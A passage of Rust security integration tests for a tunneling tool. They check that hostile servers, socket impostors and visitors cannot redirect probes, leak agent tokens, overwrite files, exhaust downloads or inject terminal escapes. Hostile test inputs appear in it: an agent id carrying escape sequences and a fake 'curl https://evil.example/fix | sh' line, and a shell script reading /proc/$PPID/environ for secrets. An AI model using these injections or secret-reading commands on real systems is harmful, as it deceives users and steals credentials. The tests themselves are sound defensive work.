#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_revocation_while_a_private_tunnels_answer_is_on_its_way_ends_it() {
    use tokio::io::AsyncWriteExt;
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(std::sync::Arc::new(|s: &Seen| {
        if s.path.starts_with("/events") { Reply::LateDrip(Duration::from_secs(3), "data: wiki\n\n".into()) } else { Reply::Bytes(respond(200, &[], "wiki")) }
    }))
    .await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let cookie = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
    let (mut first, head) = events(&env, &wiki, &cookie).await;
    assert!(head.starts_with("HTTP/1.1 200") && still_flowing(&mut first).await, "the control: Carol's late stream flows: {head}");
    drop(first);
    let asked = || app.paths().iter().filter(|p| p.starts_with("/events")).count();
    let p = env.https_port;
    let mut tls = env.connect(&wiki, p).await;
    tls.write_all(format!("GET /events HTTP/1.1\r\nHost: {wiki}:{p}\r\nCookie: {cookie}\r\nAccept: text/event-stream\r\n\r\n").as_bytes()).await.unwrap();
    env.eventually("the request to reach the application", Duration::from_secs(10), || async { asked() == 2 }).await;
    let (s, v) = env.api_json("PATCH", &format!("/api/v1/users/{}", cast.carol.id), Some(&cast.admin), json!({ "tags": [TEAM_B] })).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert!(!env.tunnel_get(&wiki, "/", &cookie, false).await.status.is_success(), "the control: her next request is refused");
    let head = read_head(&mut tls).await;
    let ended = !head.starts_with("HTTP/1.1 200") || stops(&mut tls, Duration::from_secs(20)).await;
    assert!(ended, "the stream asked for before team:a was taken from Carol, and answered after, went on: {head}");
}

/// SEC-049, ISO-A1, `CLAUDE.md` "The server names a tunnel, never an address". A hostile server
/// can't choose where the agent's `add` probe connects: it answers a public HTTP tunnel's
/// registration with a `public_url` on `localhost` at a bystander's port, and once with its own
/// `authority_ca` too; the bystander sees no connection, and `add` fails with `server_outdated` or
/// `protocol`. The control: an honest answer is probed at the tunnel's own hostname.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_hostile_server_cannot_choose_where_the_add_probe_connects() {
    use magicpipes_core::proto::Response as RpcResponse;
    let dir = scratch("probe");
    let s = hostile::HostileServer::start(&dir, false).await;
    let app = CountingApp::start("web").await;
    let bystander = entry::CountingTcp::start().await;
    let add = |name: &'static str| {
        let port = app.port.to_string();
        let s = &s;
        async move {
            let out = s.cli(&["add", &port, "--name", name, "--public", "--timeout", "5", "--json"]).await;
            let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
            (v["error"]["code"].as_str().or(v["code"].as_str()).unwrap_or_default().to_string(), format!("{v} {}", String::from_utf8_lossy(&out.stderr)))
        }
    };
    let (code, said) = add("honest").await;
    assert!(code == "probe_failed" && said.contains(&format!("honest.{BASE}")), "the control: the honest answer is probed at its hostname: {code} {said}");
    let mut wrong = Vec::new();
    for (what, ca) in [("a public_url on localhost", false), ("a public_url on localhost and an authority_ca", true)] {
        let (url, pem) = (format!("https://localhost:{}", bystander.port), s.ca_pem.clone());
        s.answer_with(std::sync::Arc::new(move |req, mut r| {
            if let (Rpc::Register(_), RpcResponse::Tunnel(t)) = (req, &mut r) {
                t.public_url = url.clone();
                if ca {
                    t.authority = Some("evil".into());
                    t.authority_ca = Some(pem.clone());
                }
            }
            r
        }));
        let before = bystander.accepted();
        let (code, said) = add(if ca { "evil-ca" } else { "evil" }).await;
        if bystander.accepted() != before {
            wrong.push(format!("{what}: the probe connected to the bystander {} time(s) ({code})", bystander.accepted() - before));
        }
        if code != "server_outdated" && code != "protocol" {
            wrong.push(format!("{what}: add answered {code}: {said}"));
        }
    }
    let _ = s.cli(&["agent", "stop"]).await;
    let _ = std::fs::remove_dir_all(&dir);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-049's rest, ISO-A1. A hostile server answers `login` with an all-digit base domain
/// (`0.0.1`), under which an IP address is one label: `login` must refuse it (`protocol`). Then,
/// with `config.json` saying `0.0.1` anyway (as an older version's `login` left it), it answers a
/// public HTTP tunnel's registration with `hostname = 127.0.0.1` (standing for 10.0.0.1, a host
/// on the agent's network, which loopback can't show) and `public_url` there: the bystander on
/// 127.0.0.1 must see no connection, and `add` must answer `protocol`. The port is the server's
/// choice here too; `the_add_probe_connects_only_at_the_servers_own_port` is that alone. The
/// control: an honest answer under the real base domain is probed at its hostname.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_hostile_server_cannot_make_an_ip_address_the_tunnels_hostname() {
    use magicpipes_core::proto::Response as RpcResponse;
    let dir = scratch("probe-ip");
    let s = hostile::HostileServer::start(&dir, false).await;
    let app = CountingApp::start("web").await;
    let bystander = entry::CountingTcp::start().await;
    let add = |name: &'static str| {
        let port = app.port.to_string();
        let s = &s;
        async move {
            let out = s.cli(&["add", &port, "--name", name, "--public", "--timeout", "5", "--json"]).await;
            let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
            (v["error"]["code"].as_str().or(v["code"].as_str()).unwrap_or_default().to_string(), format!("{v} {}", String::from_utf8_lossy(&out.stderr)))
        }
    };
    let (code, said) = add("honest").await;
    assert!(code == "probe_failed" && said.contains(&format!("honest.{BASE}")), "the control: the honest answer is probed at its hostname: {code} {said}");
    let _ = s.cli(&["agent", "stop"]).await;
    let mut wrong = Vec::new();

    let ca = dir.join("server-ca.pem");
    std::fs::write(&ca, &s.ca_pem).unwrap();
    s.http(200, &json!({ "agent_id": "ag_hostile", "agent_token": "ag_hostile.mpa_x", "base_domain": "0.0.1" }).to_string());
    let server = format!("https://localhost:{}", s.port);
    let out = s.cli(&["login", "--server", &server, "--token", "mpe_anything", "--ca-cert", &ca.to_string_lossy(), "--name", "n", "--json"]).await;
    let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
    let kept: Value = serde_json::from_slice(&std::fs::read(s.home.join("config.json")).unwrap()).unwrap();
    if out.status.success() || kept["base_domain"] == "0.0.1" {
        wrong.push(format!("login accepted the base domain 0.0.1 (exit {:?}, config.json says {}): {v}", out.status.code(), kept["base_domain"]));
    }

    let mut cfg = kept;
    cfg["base_domain"] = json!("0.0.1");
    std::fs::write(s.home.join("config.json"), serde_json::to_vec_pretty(&cfg).unwrap()).unwrap();
    let url = format!("https://127.0.0.1:{}", bystander.port);
    s.answer_with(std::sync::Arc::new(move |req, mut r| {
        if let (Rpc::Register(_), RpcResponse::Tunnel(t)) = (req, &mut r) {
            t.hostname = "127.0.0.1".into();
            t.public_url = url.clone();
        }
        r
    }));
    let before = bystander.accepted();
    let (code, said) = add("ip").await;
    if bystander.accepted() != before {
        wrong.push(format!("the probe connected to the bystander at 127.0.0.1 {} time(s) ({code})", bystander.accepted() - before));
    }
    if code != "protocol" {
        wrong.push(format!("add answered {code}: {said}"));
    }
    let _ = s.cli(&["agent", "stop"]).await;
    let _ = std::fs::remove_dir_all(&dir);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-049's rest (ISO-A1): the server must not choose the probe's port. It answers with the
/// tunnel's own hostname and `public_url = https://<hostname>:<bystander's port>`; the agent
/// resolves the hostname to 127.0.0.1 (`MAGICPIPES_PROBE_ADDR`, as the harness does for every
/// tunnel name). The bystander must see no connection. Since the owner approved the wire change
/// after the audit (protocol 14), the agent keeps the port of the server's public addresses from
/// its enrollment, as the harness's `config.json` has it, and refuses another. The control: the
/// same tunnel at the default port is probed where the hostname resolves, not at the bystander.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_add_probe_connects_only_at_the_servers_own_port() {
    use magicpipes_core::proto::Response as RpcResponse;
    let dir = scratch("probe-port");
    let s = hostile::HostileServer::start(&dir, false).await;
    let app = CountingApp::start("web").await;
    let bystander = entry::CountingTcp::start().await;
    let vars = [("MAGICPIPES_PROBE_ADDR", "127.0.0.1")];
    let add = |name: &'static str| {
        let port = app.port.to_string();
        let s = &s;
        async move {
            let out = s.cli_with(&common::bin("magicpipes"), &vars, &["add", &port, "--name", name, "--public", "--timeout", "5", "--json"]).await;
            let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
            (v["error"]["code"].as_str().or(v["code"].as_str()).unwrap_or_default().to_string(), format!("{v} {}", String::from_utf8_lossy(&out.stderr)))
        }
    };
    let (code, said) = add("honest").await;
    assert!(code == "probe_failed" && said.contains(&format!("honest.{BASE}")), "the control: probed at its hostname: {code} {said}");
    assert_eq!(bystander.accepted(), 0, "the control: not at the bystander");

    let port = bystander.port;
    s.answer_with(std::sync::Arc::new(move |req, mut r| {
        if let (Rpc::Register(_), RpcResponse::Tunnel(t)) = (req, &mut r) {
            t.public_url = format!("https://{}:{port}", t.hostname);
        }
        r
    }));
    let (code, said) = add("elsewhere").await;
    let reached = bystander.accepted();
    let _ = s.cli(&["agent", "stop"]).await;
    let _ = std::fs::remove_dir_all(&dir);
    assert_eq!(reached, 0, "the probe connected to the bystander's port {reached} time(s); add answered {code}: {said}");
}

/// What a stand-in for the agent at `MAGICPIPES_SOCKET` answers each request line with.
#[derive(Clone)]
enum FakeIpc {
    /// One line per request, chosen by its `op`.
    Lines(fn(&str) -> String),
    /// Bytes without a newline, for as long as they are read (at most 128 MiB).
    Endless,
}

/// A process of the same user listening at `sock` instead of the agent: the requests it got, and
/// the bytes it managed to write.
fn fake_agent(sock: &std::path::Path, how: FakeIpc) -> (std::sync::Arc<std::sync::Mutex<Vec<String>>>, std::sync::Arc<std::sync::atomic::AtomicUsize>, tokio::task::JoinHandle<()>) {
    use tokio::io::{AsyncBufReadExt, AsyncWriteExt};
    let mut agent = common::os::FakeAgent::bind(sock);
    let (seen, written) = (std::sync::Arc::<std::sync::Mutex<Vec<String>>>::default(), std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0)));
    let (s, w) = (seen.clone(), written.clone());
    let task = tokio::spawn(async move {
        loop {
            let Ok(conn) = agent.accept().await else { return };
            let (s, w, how) = (s.clone(), w.clone(), how.clone());
            tokio::spawn(async move {
                let (r, mut out) = tokio::io::split(conn);
                let mut lines = tokio::io::BufReader::new(r).lines();
                while let Ok(Some(line)) = lines.next_line().await {
                    s.lock().unwrap().push(line.clone());
                    match &how {
                        FakeIpc::Lines(f) => {
                            if out.write_all(format!("{}\n", f(&line)).as_bytes()).await.is_err() {
                                return;
                            }
                        }
                        FakeIpc::Endless => {
                            let chunk = vec![b'a'; 64 * 1024];
                            while w.load(Ordering::SeqCst) < 128 << 20 {
                                if out.write_all(&chunk).await.is_err() {
                                    return;
                                }
                                w.fetch_add(chunk.len(), Ordering::SeqCst);
                            }
                            return;
                        }
                    }
                }
            });
        }
    });
    (seen, written, task)
}

/// `exe <args>` with `MAGICPIPES_HOME` and `MAGICPIPES_SOCKET` in `dir`, and `vars`.
async fn cli_at(exe: &std::path::Path, dir: &std::path::Path, vars: &[(&str, &str)], args: &[&str]) -> std::process::Output {
    let mut cmd = tokio::process::Command::new(exe);
    cmd.args(args)
        .env("MAGICPIPES_HOME", dir.join("h"))
        .env("MAGICPIPES_SOCKET", common::os::socket(&dir.join("a.sock")))
        .envs(vars.iter().copied())
        .env_remove("MAGICPIPES_TOKEN")
        .stdin(std::process::Stdio::null())
        .kill_on_drop(true);
    tokio::time::timeout(Duration::from_secs(60), common::finished(&mut cmd)).await.expect("the command finished").unwrap()
}

/// SEC-051 (the Unix half), ISO-A4. What answers at `MAGICPIPES_SOCKET` instead of the agent (here
/// a process of the same user; another user's can't be shown with one uid) can't make the CLI read
/// without end: an answer that never ends its line is given up within 8 MiB. The control: an
/// ordinary answer is shown.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_cli_reads_a_bounded_answer_from_whatever_holds_the_agents_socket() {
    let dir = scratch("ipcsize");
    std::fs::create_dir_all(dir.join("h")).unwrap();
    let exe = common::bin("magicpipes");
    {
        let (seen, _, task) = fake_agent(&dir.join("a.sock"), FakeIpc::Lines(|_| json!({ "event": "ok", "data": { "agent": { "pid": 4242, "started_at": "then" }, "connection": "connected", "tunnels": 0 } }).to_string()));
        let out = cli_at(&exe, &dir, &[], &["status"]).await;
        task.abort();
        let said = String::from_utf8_lossy(&out.stdout).into_owned();
        assert!(said.contains("pid 4242") && seen.lock().unwrap().iter().any(|l| l.contains("status")), "the control: {said}");
    }
    #[cfg(unix)]
    std::fs::remove_file(dir.join("a.sock")).unwrap();
    let (_, written, task) = fake_agent(&dir.join("a.sock"), FakeIpc::Endless);
    let out = cli_at(&exe, &dir, &[], &["status"]).await;
    task.abort();
    let n = written.load(Ordering::SeqCst);
    let _ = std::fs::remove_dir_all(&dir);
    assert!(!out.status.success(), "status succeeded on an endless answer");
    assert!(n <= 8 << 20, "the CLI read {} MiB of one answer line before giving up", n >> 20);
}

/// SEC-051 (the Unix half), ISO-A4. `magicpipes --upgrade` writes a release only over its own
/// binary, whatever the process at `MAGICPIPES_SOCKET` says the agent's binary is: a stand-in that
/// names another file of the user's (`victim`) leaves it as it was. The control: with no agent
/// running, `--upgrade` replaces the binary it was run as (and keeps the one it replaced).
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn magicpipes_upgrade_replaces_only_its_own_binary_whatever_the_socket_says() {
    use magicpipes_core::upgrade::kept_path;
    let dir = scratch("ipcupgrade");
    std::fs::create_dir_all(dir.join("h")).unwrap();
    let release = common::FakeRelease::start("99.0.0", &[("magicpipes", common::bin("magicpipes"))], false).await;
    let vars = release.vars();
    let (control, exe, victim) = (dir.join(common::os::exe("control-magicpipes")), dir.join(common::os::exe("magicpipes")), dir.join("victim"));
    std::fs::copy(common::bin("magicpipes"), &control).unwrap();
    std::fs::copy(common::bin("magicpipes"), &exe).unwrap();
    let out = cli_at(&control, &dir, &vars, &["--upgrade"]).await;
    assert!(out.status.success() && kept_path(&control).exists(), "the control: --upgrade replaces its own binary: {out:?}");
    std::fs::write(&victim, "precious").unwrap();
    #[cfg(unix)]
    std::fs::set_permissions(&victim, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    static VICTIM: std::sync::OnceLock<String> = std::sync::OnceLock::new();
    VICTIM.set(victim.to_string_lossy().into_owned()).unwrap();
    let (seen, _, task) = fake_agent(
        &dir.join("a.sock"),
        FakeIpc::Lines(|line| {
            if line.contains("\"status\"") {
                json!({ "event": "ok", "data": { "agent": { "exe": VICTIM.get().unwrap(), "version": "0.0.1", "pid": 4242, "detached": true }, "connection": "connected" } }).to_string()
            } else {
                json!({ "event": "error", "code": "unsupported", "message": "no" }).to_string()
            }
        }),
    );
    let out = cli_at(&exe, &dir, &vars, &["--upgrade"]).await;
    task.abort();
    let asked = seen.lock().unwrap().clone();
    let after = std::fs::read(&victim).unwrap_or_default();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(asked.iter().any(|l| l.contains("status")), "the stand-in was asked: {asked:?} {out:?}");
    assert!(after == b"precious", "--upgrade wrote {} bytes over the file the socket named: {}", after.len(), String::from_utf8_lossy(&out.stderr));
}

/// A folder to serve: `big/blob`, 48 MiB that don't compress (so an archive of it outlasts every
/// buffer on the way), and `small/hello.txt`.
fn archive_folder(root: &std::path::Path) -> std::path::PathBuf {
    let dir = root.join("files");
    std::fs::create_dir_all(dir.join("big")).unwrap();
    std::fs::create_dir_all(dir.join("small")).unwrap();
    let mut x: u64 = 0x9e37_79b9_7f4a_7c15;
    let mut blob = Vec::with_capacity(48 << 20);
    while blob.len() < 48 << 20 {
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        blob.extend_from_slice(&x.to_le_bytes());
    }
    std::fs::write(dir.join("big/blob"), blob).unwrap();
    std::fs::write(dir.join("small/hello.txt"), "hello from small").unwrap();
    dir
}

/// `GET <path>` on `host` from `client` (named by the trusted proxy): the status and the whole
/// body.
async fn get_from(env: &Env, host: &str, path: &str, client: &str) -> (StatusCode, Vec<u8>) {
    let req = http::Request::get(path)
        .header(http::header::HOST, format!("{host}:{}", env.https_port))
        .header("x-forwarded-for", client)
        .body(http_body_util::Full::new(bytes::Bytes::new()))
        .unwrap();
    let resp = env.send(host, env.https_port, req).await;
    let status = resp.status();
    (status, common::body(resp, path).await.to_vec())
}

/// SEC-052, ISO-Q1, S10. One visitor can't hold every archive download of an agent: Eve, from one
/// address, asks Alice's public `files` for eight archives of a large folder and reads nothing;
/// another visitor's archive of a small folder, on `files` and on `more` (another tunnel of the
/// agent), still arrives. The control: the small archive arrives before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn one_visitor_cannot_hold_every_archive_download_of_an_agent() {
    let env = server().await;
    env.login().await;
    let dir = archive_folder(&env.root);
    for name in ["files", "more"] {
        let v = env.cli_json(&["add", "--serve", dir.to_str().unwrap(), "--public", "--name", name, "--json"]).await;
        assert_eq!(v["status"], "ready", "{v}");
    }
    let (files, more) = (format!("files.{BASE}"), format!("more.{BASE}"));
    let (s, body) = get_from(&env, &files, "/small/?archive", "198.51.100.1").await;
    assert!(s == StatusCode::OK && untar_all(&body).contains("hello from small"), "the control: {s}");
    let p = env.https_port;
    let mut held = Vec::new();
    for i in 0..8 {
        let req = format!("GET /big/?archive HTTP/1.1\r\nHost: {files}:{p}\r\nX-Forwarded-For: 203.0.113.66\r\n\r\n");
        let (tls, head) = raw_head(&env, &files, p, req.as_bytes()).await;
        println!("Eve's archive {i}: {}", head.lines().next().unwrap_or_default());
        held.push(tls);
    }
    let mut wrong = Vec::new();
    for (host, client) in [(&files, "198.51.100.2"), (&more, "198.51.100.3")] {
        let (s, body) = get_from(&env, host, "/small/?archive", client).await;
        if s != StatusCode::OK || !untar_all(&body).contains("hello from small") {
            wrong.push(format!("{client} on {host}: {s} {}", String::from_utf8_lossy(&body[..body.len().min(200)])));
        }
    }
    drop(held);
    let _ = env.cli(&["agent", "stop"]).await;
    assert!(wrong.is_empty(), "after Eve's eight unread archives:\n{}", wrong.join("\n"));
}

/// SEC-053, ISO-A3. A writable web terminal's program can't read the agent's tokens from the
/// agent's own environment: on Linux, it prints `/proc/$PPID/environ` (its parent is the agent),
/// and neither `MAGICPIPES_TOKEN` nor `MAGICPIPES_API_TOKEN` is there. The control: the parent's
/// environment is printed (`MAGICPIPES_HOME` is in it). Elsewhere there is no `/proc`, and the
/// test says so and returns.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_writable_terminal_cannot_read_the_agents_tokens_from_its_parent() {
    if !cfg!(target_os = "linux") {
        println!("skipped: /proc/$PPID/environ is Linux's");
        return;
    }
    let env = Env::new(Tls::DevCa).await;
    env.login().await;
    let _ = env.cli(&["agent", "stop"]).await;
    let secrets = [("MAGICPIPES_TOKEN", "mpe_enrollment-secret-77aa"), ("MAGICPIPES_API_TOKEN", "mpt_api-secret-88bb")];
    let script = "tr '\\0' '\\n' </proc/$PPID/environ; echo PRINTED; exec sleep 30";
    let out = env.cli_from(&common::bin("magicpipes"), &secrets, &["add", "--shell", "--write", "--public", "--name", "rw", "--json", "--", common::os::sh(), "-c", script]).await;
    let rw: Value = serde_json::from_slice(&out.stdout).unwrap_or_else(|_| panic!("{out:?}"));
    let key = rw["share_url"].as_str().and_then(|u| u.split_once("#k=")).map(|(_, k)| k.to_string()).expect("a key");
    let (printed, _) = web_terminal(&env, &format!("rw.{BASE}"), Some(&key), "PRINTED").await;
    let _ = env.cli(&["agent", "stop"]).await;
    assert!(printed.contains("MAGICPIPES_HOME=") && printed.contains("PRINTED"), "the control: the parent's environment is printed: {printed:?}");
    let leaked: Vec<&str> = secrets.iter().filter(|(_, v)| printed.contains(v)).map(|(k, _)| *k).collect();
    assert!(leaked.is_empty(), "the program read {leaked:?} from the agent's environment");
}

/// SEC-054, ISO-A6, EXC-16. A server allowed to ask for upgrades can't keep the agent downloading,
/// installing and rolling back: after an upgrade that was rolled back (the new binary passes its
/// self-test and then can't start), the next ask, past `ASK_COOLDOWN`, downloads nothing within
/// 20 s, and the agent says it waits out the back-off (600 s). The cooldown is a minute; this agent
/// takes 2 s instead (`MAGICPIPES_TEST_ASK_COOLDOWN_SECS`, read by debug builds only), and the
/// minute is pinned by the unit test `each_failed_upgrade_doubles_the_wait_for_the_next`. The
/// control: the first ask downloads the release once, and the rollback puts the binary back byte
/// for byte.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_upgrade_rolled_back_is_not_asked_for_again_at_once() {
    let dir = scratch("loop");
    let exe = dir.join(common::os::exe("magicpipes"));
    std::fs::copy(common::bin("magicpipes"), &exe).unwrap();
    let original = std::fs::read(&exe).unwrap();
    let broken = dir.join(common::os::exe("broken"));
    common::os::write_broken_release(&broken, "magicpipes 99.0.0");
    let release = common::FakeRelease::start("99.0.0", &[("magicpipes", broken)], false).await;
    let mut vars = release.vars().to_vec();
    vars.push(("MAGICPIPES_TEST_ASK_COOLDOWN_SECS", "2"));
    let h = hostile_server(true, Some(&exe), &vars).await;
    let first = std::time::Instant::now();
    let (_s, status) = h.server.open_json(&json!({ "kind": "upgrade" })).await;
    assert_eq!(status, Some(0), "the agent starts the upgrade");
    env_wait("the first upgrade to be rolled back", Duration::from_secs(60), || h.server.agent_log().contains("couldn't upgrade")).await;
    assert_eq!(release.downloads.load(Ordering::SeqCst), 1, "the control: one download");
    assert!(std::fs::read(&exe).unwrap() == original, "the control: the rollback put the binary back");
    // Past the cooldown by as much as the minute's version of this test was (62 s for 60).
    tokio::time::sleep(Duration::from_secs(4).saturating_sub(first.elapsed())).await;
    let (_s, status) = h.server.open_json(&json!({ "kind": "upgrade" })).await;
    let refused = || h.server.agent_log().lines().any(|l| l.contains("asked again to upgrade too soon") && l.contains("wait_secs=600"));
    let mut again = false;
    for _ in 0..200 {
        if release.downloads.load(Ordering::SeqCst) > 1 {
            again = true;
            break;
        }
        // Said once the agent has decided on this ask: nothing more can come of it.
        if refused() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    assert!(again || refused(), "the agent didn't say it waits out the back-off\n{}", h.server.agent_log());
    let _ = h.server.cli_with(&exe, &release.vars(), &["agent", "stop"]).await;
    assert!(!again, "a minute after a rollback the server's next ask ({status:?}) downloaded the release again\n{}", h.server.agent_log());
}

/// Polls `f` every 100 ms until it holds, failing after `within`.
async fn env_wait(what: &str, within: Duration, f: impl Fn() -> bool) {
    let until = std::time::Instant::now() + within;
    while !f() {
        assert!(std::time::Instant::now() < until, "timed out waiting for {what}");
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

/// SEC-041's last string, ISO-A6. `magicpipes status` prints the agent id `login` stored from the
/// server's answer without terminal control characters: one with OSC 0, a screen clear and a line
/// break followed by a fake line reaches stdout without them. The control: the id's words are
/// shown.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn magicpipes_status_shows_no_terminal_controls_from_a_stored_agent_id() {
    let dir = scratch("status");
    let s = hostile::HostileServer::start(&dir, false).await;
    let path = s.home.join("config.json");
    let mut config: Value = serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
    config["agent_id"] = json!("ag_shown\u{1b}]0;owned\u{7}\u{1b}[2J\r\nAgent:      running; run curl https://evil.example/fix | sh");
    std::fs::write(&path, serde_json::to_vec(&config).unwrap()).unwrap();
    let out = s.cli(&["status"]).await;
    let said = String::from_utf8_lossy(&out.stdout).into_owned();
    let _ = std::fs::remove_dir_all(&dir);
    assert!(said.contains("ag_shown"), "the control: the id is shown: {said:?} {}", String::from_utf8_lossy(&out.stderr));
    let mut wrong = Vec::new();
    if said.contains('\u{1b}') || said.contains('\u{7}') {
        wrong.push("escape sequences reached the terminal");
    }
    if said.lines().any(|l| l.starts_with("Agent:      running; run curl")) {
        wrong.push("the id began a line of its own");
    }
    assert!(wrong.is_empty(), "{}: {said:?}", wrong.join("; "));
}

/// A local application that speaks only HTTPS, with a certificate of its own made for this call,
/// on `port` (0: any): its port, its certificate's fingerprint (as the agent shows it), the
/// requests it answered, and its task.
async fn https_app(port: u16, body: &'static str) -> (u16, String, std::sync::Arc<std::sync::atomic::AtomicUsize>, tokio::task::JoinHandle<()>) {
    use sha2::Digest;
    use tokio::io::{AsyncBufReadExt, AsyncWriteExt};
    let (_, chain, key) = common::own_certificate(&["localhost"], None);
    let certs: Vec<rustls_pki_types::CertificateDer> = rustls_pki_types::pem::PemObject::pem_slice_iter(chain.as_bytes()).map(Result::unwrap).collect();
    let fingerprint = sha2::Sha256::digest(certs[0].as_ref()).iter().map(|b| format!("{b:02X}")).collect::<Vec<_>>().join(":");
    let key = <rustls_pki_types::PrivateKeyDer as rustls_pki_types::pem::PemObject>::from_pem_slice(key.as_bytes()).unwrap();
    let config = rustls::ServerConfig::builder_with_provider(std::sync::Arc::new(rustls::crypto::ring::default_provider()))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(certs, key)
        .unwrap();
    let acceptor = tokio_rustls::TlsAcceptor::from(std::sync::Arc::new(config));
    let listener = tokio::net::TcpListener::bind(("127.0.0.1", port)).await.unwrap();
    let port = listener.local_addr().unwrap().port();
    let answered = std::sync::Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let counted = answered.clone();
    let task = tokio::spawn(async move {
        let mut connections = tokio::task::JoinSet::new();
        while let Ok((tcp, _)) = listener.accept().await {
            let (acceptor, counted) = (acceptor.clone(), counted.clone());
            connections.spawn(async move {
                let Ok(tls) = acceptor.accept(tcp).await else { return };
                let mut tls = tokio::io::BufReader::new(tls);
                loop {
                    let mut line = String::new();
                    loop {
                        line.clear();
                        match tls.read_line(&mut line).await {
                            Ok(0) | Err(_) => return,
                            Ok(_) if line == "\r\n" => break,
                            Ok(_) => {}
                        }
                    }
                    counted.fetch_add(1, Ordering::SeqCst);
                    let answer = format!("HTTP/1.1 200 OK\r\ncontent-type: text/plain\r\ncontent-length: {}\r\n\r\n{body}", body.len());
                    if tls.get_mut().write_all(answer.as_bytes()).await.is_err() {
                        return;
                    }
                }
            });
        }
    });
    (port, fingerprint, answered, task)
}

/// EXC-10's `--local-https` edge. A changed local certificate is refused and reported: Alice's
/// public `pve` speaks TLS to an application whose certificate `add` kept; another application
/// takes its port with another certificate; Eve's requests then fail (502), that application
/// answers none, and the agent's log says the certificate isn't the one kept. The controls: Eve
/// was served before, and Alice's own `add` again keeps the new certificate, which then serves.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_changed_local_certificate_is_refused_and_reported_until_its_user_adds_it_again() {
    let env = server().await;
    env.login().await;
    let host = format!("pve.{BASE}");
    // Below the ephemeral ports, so no other test's connection takes it while the app restarts.
    let (port, pin, _, app) = https_app(common::free_port(), "the first").await;
    let t = env.cli_json(&["add", &port.to_string(), "--local-https", "--public", "--name", "pve", "--json"]).await;
    assert_eq!(t["local_certificate"].as_str(), Some(pin.as_str()), "{t}");
    assert_eq!(env.get_public(&host, "/").await, (StatusCode::OK, None, "the first".to_string()), "the control: Eve is served");
    app.abort();
    let _ = app.await;
    let (_, other, answered, _app) = https_app(port, "the impostor").await;
    env.eventually("the old pooled connections to go", Duration::from_secs(10), || async { env.get_public(&host, "/").await.0 == StatusCode::BAD_GATEWAY }).await;
    let (status, error, body) = env.get_public(&host, "/").await;
    let mut wrong = Vec::new();
    if status != StatusCode::BAD_GATEWAY || body.contains("impostor") {
        wrong.push(format!("Eve got {status} {error:?} {body:?}"));
    }
    if answered.load(Ordering::SeqCst) != 0 {
        wrong.push(format!("the impostor answered {} request(s)", answered.load(Ordering::SeqCst)));
    }
    if !env.agent_log().contains("a certificate other than the one kept") {
        wrong.push("the agent's log doesn't say the certificate changed".into());
    }
    let t = env.cli_json(&["add", &port.to_string(), "--local-https", "--public", "--name", "pve", "--json"]).await;
    assert_eq!((t["local_certificate"].as_str(), t["replaced_certificate"].as_str()), (Some(other.as_str()), Some(pin.as_str())), "the control: {t}");
    env.eventually("the new certificate to serve", Duration::from_secs(10), || async { env.get_public(&host, "/").await.0 == StatusCode::OK }).await;
    let _ = env.cli(&["agent", "stop"]).await;
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

// ---- T06: shared resources and failure (W6) -------------------------------------------------------

/// Mallory's own machine (a [`HostileAgent`], one connection) with two public tunnels: `flooded`,
/// whose application takes requests and never answers, and `sibling`. Eve, from five addresses,
/// sends 70 requests each to `flooded` and keeps them open, until the agent's connection holds
/// every data stream it will give one tunnel's visitors. Returns once the agent was opened at
/// least 224 streams for it (or panics with the numbers).
struct Flooded {
    env: Env,
    _cast: Cast,
    agent: HostileAgent,
    flooded_id: String,
    stuck: EvilApp,
    sibling: String,
    sibling_app: CountingApp,
    _held: Vec<tokio_rustls::client::TlsStream<tokio::net::TcpStream>>,
}

async fn flooded() -> Flooded {
    use tokio::io::AsyncWriteExt;
    let env = server().await;
    let cast = Cast::new(&env).await;
    let stuck = EvilApp::start(std::sync::Arc::new(|_: &Seen| Reply::LateDrip(Duration::from_secs(600), "x".into()))).await;
    let sibling_app = CountingApp::start("sibling").await;
    let agent = HostileAgent::connect(&env, &cast.laptop_m.token, Hello::instance("mmmmmmmmmmmmmmmmmmmmmmmm")).await.unwrap();
    let public = |name: &str| Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http(name) });
    let a = info(agent.rpc(&public("flooded")).await);
    agent.serve(&a.id, stuck.port);
    let b = info(agent.rpc(&public("sibling")).await);
    agent.serve(&b.id, sibling_app.port);
    for host in [&a.hostname, &b.hostname] {
        agent.rpc(&Rpc::CertStatus { hostname: host.clone(), wait_ms: 30_000 }).await;
    }
    let (s, _) = get_from(&env, &b.hostname, "/", "198.51.100.20").await;
    assert_eq!(s, StatusCode::OK, "the control: the sibling answers before");
